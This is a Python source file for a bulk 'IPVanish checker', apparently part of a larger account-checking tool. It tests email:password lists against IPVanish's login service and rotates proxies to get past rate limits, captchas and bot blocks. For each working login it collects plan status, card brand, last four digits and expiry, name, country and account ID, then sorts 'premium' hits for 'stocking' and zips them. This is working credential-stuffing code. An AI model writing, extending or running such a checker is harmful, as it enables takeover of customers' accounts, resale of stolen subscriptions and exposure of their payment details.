"""IPVanish checker (requests-only, no browser).

Route (from Mohamad's ipvanish_checker.py text analysis
2026-12-16; our own implementation, script never run):
  POST idp.sso.ipvanish.com/  AWS Cognito InitiateAuth
  USER_PASSWORD_AUTH -> AccessToken
  GET account.ipvanish.com/api-v4/customer/me (Bearer)
Capture from customer/me: isActive/isLocked/isBanned/isTrial,
planType/plan, accountStatus/status, subscription end/expiry,
products, plus deep payment/price/auto-renew/country/member
fields when exposed + extra_fields (secrets stripped).
Strict: premium only isActive=true + explicit paid plan/product
+ not expired/on-hold/trial. Locked/banned = Problem (never
stocked), MFA challenge = 2FA, reset/unconfirmed = Problem,
no plan evidence = plan-unknown (never Free/stocked).
Credentials only direct/owned egress, rotation on infra.
"""
from __future__ import annotations

import os
import re
import threading
import time

import streamcheck as sc

SERVICE = "IPVanish"
EMOJI = "🛡️"
CMD = "ipvanish"
TV_CMD = "ipvanish"
BULK_CAP = 500
BULK_CONCURRENCY = 8
BULK_DELAY_S = 0
GATE_START = 4
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
SIGNIN_URL = os.environ.get("IPVANISH_SIGNIN_URL",
                            "https://idp.sso.ipvanish.com/")
ME_URL = os.environ.get(
    "IPVANISH_ME_URL",
    "https://account.ipvanish.com/api-v4/customer/me")
CLIENT_ID = os.environ.get("IPVANISH_CLIENT_ID",
                           "4ec6gq3ktcm5g5f2p134ot7qi2")
SESSION_COOKIE_NAMES = ()

parse_ipvanish_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_ipvanish_cookies(data, filename=""):
    return []


def extract_ipvanish_code(text):
    return None


def _proxies():
    env = os.environ.get("IPVANISH_PROXIES", "").strip()
    if env:
        return [p.strip() or None
                for p in env.split(",")]
    return ["socks5h://127.0.0.1:%d" % p
                     for p in (18081, 18082, 18083,
                               18084, 18085)]


_ROT = {"idx": 0, "bad_until": {}}
_ROT_LOCK = threading.Lock()


def _next_proxy(bad="__none__"):
    pool = _proxies()
    now = time.time()
    with _ROT_LOCK:
        if bad != "__none__":
            _ROT["bad_until"][str(bad)] = now + 120
        for step in range(len(pool)):
            cand = pool[(_ROT["idx"] + step) % len(pool)]
            if _ROT["bad_until"].get(str(cand), 0) <= now:
                _ROT["idx"] = (_ROT["idx"] + step + 1) % len(pool)
                return cand
        cand = pool[_ROT["idx"] % len(pool)]
        _ROT["idx"] = (_ROT["idx"] + 1) % len(pool)
        return cand


def _session(proxy=None):
    return sc.make_session("https://account.ipvanish.com/",
                           "https://my.ipvanish.com/",
                           proxy=proxy)


def _fail(verdict, detail, email=None, problem=False):
    cap = {"email_masked": sc.mask_email(email),
           "checked_at": sc.checked_at()}
    if problem:
        cap["problem"] = True
        cap["problem_reason"] = detail
    return {"alive": False, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": cap, "token": None}


_SENSITIVE = {"accesstoken", "idtoken", "refreshtoken",
              "token", "password", "email", "mail", "phone",
              "address", "ip", "session", "cookie",
              "cardnumber", "card_number", "pan", "cvv",
              "cvc", "secret", "apikey", "api_key",
              "dateofbirth", "dob"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if re.sub(r"[^a-z_]", "", str(k).lower()) \
                    in _SENSITIVE:
                continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v:
                    _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40]
                                          for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:3]:
                        _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                text = v if isinstance(v, (bool, int, float)) \
                    else str(v)[:90]
                if isinstance(text, str) and "@" in text:
                    continue
                out[path] = text
    elif isinstance(obj, list):
        for x in obj[:3]:
            _flatten(x, prefix, out, depth + 1)
    return out


def _extra_fields(body):
    if not isinstance(body, dict):
        return {}
    return dict(list(_flatten(body).items())[:80])


def _products(body):
    raw = sc.deep(body, ("products",))
    out = []
    if isinstance(raw, dict):
        raw = raw.get("products") or raw.get("items") or []
    if isinstance(raw, list):
        for item in raw:
            if isinstance(item, dict):
                name = (item.get("name") or item.get("title")
                        or item.get("product")
                        or item.get("sku") or item.get("id"))
                if name:
                    out.append(str(name))
            elif item:
                out.append(str(item))
    elif raw:
        out.append(str(raw))
    return out


_PAID_HINTS = ("vpn", "paid", "premium", "gold", "pro",
               "subscription", "monthly", "annual", "yearly",
               "unlimited", "ipvanish")


def build_capture(email, body, live_check=""):
    body = body if isinstance(body, dict) else {}
    # customer/me may wrap in data/customer/user
    obj = body
    for key in ("data", "customer", "user", "result"):
        if isinstance(body.get(key), dict) and (
                "isActive" in body[key]
                or "plan" in body[key]
                or "planType" in body[key]):
            obj = body[key]
            break
    is_active = sc.deep(obj, ("isActive", "is_active",
                              "active"))
    if not isinstance(is_active, bool):
        is_active = None
    is_locked = sc.deep(obj, ("isLocked", "is_locked",
                              "locked"))
    is_banned = sc.deep(obj, ("isBanned", "is_banned",
                              "banned"))
    is_trial = sc.deep(obj, ("isTrial", "is_trial", "trial"))
    plan_type = sc.scalar(sc.deep(obj, ("planType",
                                        "plan_type")))
    plan_raw = sc.scalar(sc.deep(obj, ("plan", "planName",
                                       "plan_name",
                                       "subscriptionPlan")))
    status = sc.scalar(sc.deep(obj, ("accountStatus",
                                     "status",
                                     "subscriptionStatus",
                                     "subscription_status")))
    expiry = None
    for key in ("subscriptionEndDate", "expirationDate",
                "expDate", "endDate", "expiresAt",
                "renewalDate", "validUntil", "expiry",
                "nextBillingDate", "next_billing_date"):
        val = sc.deep(obj, (key,))
        if val:
            expiry = sc.fmt_date(val)
            if expiry and re.match(r"\d{4}-\d{2}-\d{2}",
                                   str(expiry)):
                break
            expiry = None
    days = sc.days_left(expiry)
    products = _products(obj)
    low = " ".join(str(x or "") for x in (
        plan_type, plan_raw, status, " ".join(products))
    ).lower()
    problem = bool(is_locked is True or is_banned is True
                   or any(w in low for w in (
                       "banned", "suspended", "disabled",
                       "locked", "terminated",
                       "restricted", "deactivated"))) or None
    on_hold = bool(any(w in low for w in (
        "on_hold", "on hold", "grace", "past_due",
        "past due", "paused", "payment_failed",
        "payment failed"))) or None
    free_plan = bool(plan_type and str(plan_type).lower()
                     in ("free", "trial")) or \
        "free" in str(plan_raw or "").lower()
    paid_evidence = bool(
        (plan_type and str(plan_type).lower()
         not in ("free", "trial", "none"))
        or (plan_raw and not free_plan)
        or any(any(h in p.lower() for h in _PAID_HINTS)
               and "default" not in p.lower()
               for p in products))
    expired = bool(days is not None and days < 0) or \
        str(status or "").lower() in (
            "expired", "cancelled_ended", "canceled_ended",
            "ended", "lapsed")
    cancelled = "cancel" in low
    plan = plan_raw or plan_type or (
        ", ".join(products) if products else None)
    if problem:
        is_premium, plan_active, plan_unknown = \
            False, False, False
        sub_status = "Problem"
    elif on_hold and paid_evidence:
        is_premium, plan_active, plan_unknown = \
            False, False, False
        sub_status = "On Hold"
    elif expired and paid_evidence:
        is_premium, plan_active, plan_unknown = \
            False, False, False
        sub_status = "Expired"
    elif is_trial is True:
        is_premium, plan_active, plan_unknown = \
            False, False, False
        sub_status = "Trial"
        plan = plan or "Trial"
    elif is_active is True and paid_evidence \
            and not free_plan:
        is_premium, plan_active, plan_unknown = \
            True, True, False
        sub_status = "Active"
        if plan and "ipvanish" not in str(plan).lower() \
                and "premium" not in str(plan).lower():
            plan = "IPVanish " + str(plan).title()
    elif is_active is False or free_plan:
        # Explicit inactive/free = Free (expired paid handled
        # above when expiry/status proves it).
        if paid_evidence and (expiry or status):
            is_premium, plan_active, plan_unknown = \
                False, False, False
            sub_status = "Expired"
        else:
            is_premium, plan_active, plan_unknown = \
                False, False, False
            sub_status = "Free"
            plan = "Free"
            expiry = days = None
    else:
        is_premium, plan_active, plan_unknown = \
            None, None, True
        sub_status = "Plan unknown"
    auto_renew = sc.deep(obj, ("autoRenew", "auto_renew",
                               "isAutoRenew", "renews",
                               "renewalEnabled"))
    if not isinstance(auto_renew, bool):
        auto_renew = sc.scalar(auto_renew)
    if auto_renew is None and cancelled and is_premium:
        auto_renew = False
    price = sc.deep(obj, ("price", "amount", "planPrice",
                          "plan_price", "recurringPrice"))
    currency = sc.deep(obj, ("currency", "currencyCode",
                             "currency_code"))
    payment = sc.deep(obj, ("paymentMethod", "payment_method",
                            "billingProvider", "provider",
                            "store", "gateway"))
    if isinstance(payment, dict):
        payment = (payment.get("type") or payment.get("brand")
                   or payment.get("name"))
    brand = sc.deep(obj, ("cardBrand", "card_brand", "brand"))
    last4 = sc.deep(obj, ("last4", "cardLast4", "card_last4",
                          "lastDigits", "last_digits"))
    if last4 is not None:
        digits = re.sub(r"\D", "", str(last4))
        last4 = digits[-4:] if len(digits) >= 4 else None
    card_exp = sc.deep(obj, ("cardExpiry", "card_expiry",
                             "cardExp", "expiryMonth"))
    country = sc.deep(obj, ("country", "countryCode",
                            "country_code"))
    if isinstance(country, dict):
        country = country.get("code") or country.get("name")
    member_since = sc.fmt_date(sc.deep(obj, (
        "memberSince", "member_since", "createdAt",
        "created_at", "registrationDate", "joinDate",
        "signupDate")))
    if member_since and not re.match(r"\d{4}-\d{2}-\d{2}",
                                     str(member_since)):
        member_since = None
    name = sc.deep(obj, ("firstName", "name", "fullName"))
    last_name = sc.deep(obj, ("lastName",))
    if name and last_name and str(last_name) not in str(name):
        name = "%s %s" % (name, last_name)
    cap = {
        "membership": ("Premium" if is_premium is True
                       and plan_active else
                       "Problem" if problem else
                       "On-Hold" if sub_status == "On Hold"
                       else "Expired"
                       if sub_status == "Expired" else
                       "Trial" if sub_status == "Trial"
                       else "Free" if sub_status == "Free"
                       else "Plan unknown"),
        "plan": plan,
        "plan_type": plan_type,
        "products": ", ".join(products) if products else None,
        "is_active": is_active,
        "is_trial": is_trial if isinstance(is_trial, bool)
        else sc.scalar(is_trial),
        "subscription_status": sub_status,
        "account_status": status,
        "is_premium": is_premium,
        "plan_active": plan_active,
        "plan_unknown": True if plan_unknown else None,
        "expiry": expiry,
        "next_payment_date": expiry if is_premium else None,
        "days_left": days,
        "auto_renew": auto_renew,
        "on_hold": on_hold,
        "cancelled": True if cancelled else None,
        "price": sc.scalar(price),
        "currency": sc.scalar(currency),
        "payment_method": sc.scalar(payment),
        "card_brand": sc.scalar(brand),
        "card_last4": sc.scalar(last4),
        "card_expiry": sc.scalar(card_exp),
        "username": sc.scalar(sc.deep(obj, (
            "username", "login", "userName"))),
        "name": sc.scalar(name),
        "email_masked": sc.mask_email(email),
        "email_verified": sc.deep(obj, (
            "emailVerified", "email_verified",
            "isEmailVerified")),
        "country": sc.scalar(country),
        "member_since": member_since,
        "account_id": sc.scalar(sc.deep(obj, (
            "customerId", "customer_id", "userId",
            "user_id", "id"))),
        "problem": problem,
        "problem_reason": ("Account locked/banned"
                           if problem else None),
        "extra_fields": _extra_fields(obj),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    if not isinstance(cap["email_verified"], bool):
        cap["email_verified"] = sc.scalar(
            cap["email_verified"])
    return cap


def _login_once(email, password, s):
    headers = {
        "accept": "*/*",
        "content-type": "application/x-amz-json-1.1",
        "origin": "https://sso.ipvanish.com",
        "referer": "https://sso.ipvanish.com/",
        "x-amz-target":
            "AWSCognitoIdentityProviderService.InitiateAuth",
        "x-amz-user-agent": "aws-amplify/6.3.8 auth/4 framework/2",
    }
    payload = {"AuthFlow": "USER_PASSWORD_AUTH",
               "AuthParameters": {"USERNAME": email,
                                  "PASSWORD": password},
               "ClientId": CLIENT_ID}
    try:
        resp = s.post(SIGNIN_URL, json=payload,
                      headers=headers, timeout=12,
                      allow_redirects=False)
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return ("rotate", verdict,
                "IPVanish login %s — password NOT proven "
                "wrong." % type(exc).__name__)
    text = resp.text or ""
    data = sc.resp_json(resp)
    low = (text + " " + str(data)).lower()
    challenge = data.get("ChallengeName") if isinstance(
        data, dict) else None
    if challenge:
        if challenge in ("SMS_MFA", "SOFTWARE_TOKEN_MFA",
                         "SELECT_MFA_TYPE", "MFA_SETUP",
                         "SMS_OTP"):
            cap = {"email_masked": sc.mask_email(email),
                   "twofa": True, "is_premium": None,
                   "plan_active": None,
                   "subscription_status": "2FA",
                   "checked_at": sc.checked_at()}
            return {"alive": True, "verdict": "twofa",
                    "detail": "IPVanish password proven, "
                              "MFA required (%s) — never "
                              "stocked." % challenge,
                    "email": email, "capture": cap,
                    "token": None}
        if challenge == "NEW_PASSWORD_REQUIRED":
            return _fail("problem",
                         "IPVanish new password required "
                         "— never stocked.", email,
                         problem=True)
        return _fail("login_rejected",
                     "IPVanish challenge %s — plan NOT "
                     "proven." % challenge, email)
    token = None
    if isinstance(data, dict):
        token = ((data.get("AuthenticationResult") or {})
                 .get("AccessToken"))
    if token:
        try:
            me = s.get(ME_URL, timeout=12, headers={
                "accept": "*/*",
                "referer": "https://my.ipvanish.com/",
                "origin": "https://my.ipvanish.com",
                "authorization": "Bearer " + token})
        except Exception as exc:
            verdict = ("network_timeout"
                       if sc._is_timeout(exc) else "network")
            return ("rotate", verdict,
                    "IPVanish customer/me %s — password "
                    "proven, plan NOT proven."
                    % type(exc).__name__)
        if me.status_code == 200:
            cap = build_capture(email, sc.resp_json(me),
                                live_check="login ok")
            cap["login_route"] = \
                "ipvanish mail:pass (Cognito SSO)"
            return {"alive": True, "verdict": "alive",
                    "detail": "IPVanish login ok.",
                    "email": email, "capture": cap,
                    "token": None}
        if me.status_code in (401, 403, 429) \
                or me.status_code >= 500:
            return ("rotate", "bot_blocked"
                    if me.status_code in (401, 403)
                    else "rate_limited"
                    if me.status_code == 429 else "network",
                    "IPVanish customer/me HTTP %s — "
                    "password proven, plan NOT proven."
                    % me.status_code)
        return _fail("login_rejected",
                     "IPVanish customer/me HTTP %s — plan "
                     "NOT proven." % me.status_code, email)
    if "incorrect username or password" in low \
            or "usernotfound" in low \
            or "notauthorized" in low:
        return _fail("wrong_password",
                     "IPVanish email/password doesn't match.",
                     email)
    if "usernotconfirmed" in low:
        return _fail("problem",
                     "IPVanish user not confirmed — never "
                     "stocked.", email, problem=True)
    if "passwordresetrequired" in low:
        return _fail("problem",
                     "IPVanish password reset required — "
                     "never stocked.", email, problem=True)
    if any(w in low for w in ("locked", "suspended",
                              "disabled")):
        return _fail("problem",
                     "IPVanish account locked/suspended/"
                     "disabled — never stocked.", email,
                     problem=True)
    if resp.status_code == 429 or any(w in low for w in (
            "toomanyrequests", "limitexceeded",
            "toomanyfailedattempts", "too many")):
        return ("rotate", "rate_limited",
                "IPVanish rate-limited — password NOT "
                "proven wrong.")
    if any(w in low for w in ("captcha", "cf-chl",
                              "verify you are human")):
        return ("rotate", "captcha",
                "IPVanish captcha — password NOT tested.")
    if resp.status_code == 418:
        return ("rotate", "bot_blocked",
                "IPVanish HTTP 418 (teapot gate) — password "
                "NOT proven wrong; rotating egress.")
    if resp.status_code == 403:
        return ("rotate", "bot_blocked",
                "IPVanish blocked (HTTP 403) — password "
                "NOT tested; rotating egress.")
    if resp.status_code >= 500:
        return ("rotate", "network",
                "IPVanish server HTTP %s — password NOT "
                "proven wrong." % resp.status_code)
    return _fail("login_rejected",
                 "IPVanish login rejected (HTTP %s) — "
                 "password NOT proven wrong."
                 % resp.status_code, email)


def check_ipvanish_account(email, password, session=None):
    if session is not None:
        result = _login_once(email, password, session)
        if isinstance(result, tuple):
            return _fail(result[1], result[2], email)
        return result
    attempts = 3
    proxy = _next_proxy()
    last = None
    for attempt in range(attempts):
        result = _login_once(email, password,
                             _session(proxy=proxy))
        if not (isinstance(result, tuple) and result
                and result[0] == "rotate"):
            return result
        last = result
        if attempt + 1 >= attempts:
            break
        proxy = _next_proxy(bad=proxy)
    return _fail(last[1] if last else "bot_blocked",
                 (last[2] if last else
                  "IPVanish blocked on every egress — "
                  "password NOT tested."), email)


def check_ipvanish_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "IPVanish cookie checking is not proven — "
                 "send mail:pass instead.")


def try_ipvanish_tv_login(code, accounts,
                          session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "IPVanish has no TV code login here.",
            "tried": 0, "account": None}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("PlanType", "plan_type"), ("Products", "products"),
    ("IsActive", "is_active"), ("Trial", "is_trial"),
    ("Status", "subscription_status"),
    ("AccountStatus", "account_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("DaysLeft", "days_left"), ("AutoRenew", "auto_renew"),
    ("OnHold", "on_hold"), ("Cancelled", "cancelled"),
    ("Price", "price"), ("Currency", "currency"),
    ("Payment", "payment_method"),
    ("CardBrand", "card_brand"), ("CardLast4", "card_last4"),
    ("CardExpiry", "card_expiry"),
    ("Username", "username"), ("Name", "name"),
    ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Country", "country"), ("MemberSince", "member_since"),
    ("ExtraFields", "extra_fields"),
    ("AccountID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "price", "currency",
            "payment_method", "card_brand", "card_last4",
            "card_expiry"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "plan_type", "products",
      "is_active", "is_trial", "subscription_status",
      "account_status", "is_premium", "plan_active",
      "expiry", "next_payment_date", "days_left",
      "auto_renew", "on_hold", "cancelled", "price",
      "currency")),
    ("Payment", "card", "💳",
     ("payment_method", "card_brand", "card_last4",
      "card_expiry")),
    ("Account", "user", "👤",
     ("username", "name", "email_masked",
      "email_verified", "country", "member_since",
      "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA,
                            mailpass)


def format_ipvanish_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_ipvanish_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail,
                             CMD)


def format_ipvanish_progress(done, total, hits=0, premium=0,
                             free=0, failed=0,
                             stage="checking", skipped=0,
                             elapsed_s=None, last_hits=None,
                             bad=None, errors=None, on_hold=0,
                             expired=0):
    return sc.format_progress(
        SERVICE, EMOJI, done, total, hits, premium, free,
        failed, stage, skipped, elapsed_s=elapsed_s,
        last_hits=last_hits, bad=bad, errors=errors,
        on_hold=on_hold, expired=expired)


def format_ipvanish_summary(results, total, meta=None,
                            stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results,
                                source_name)
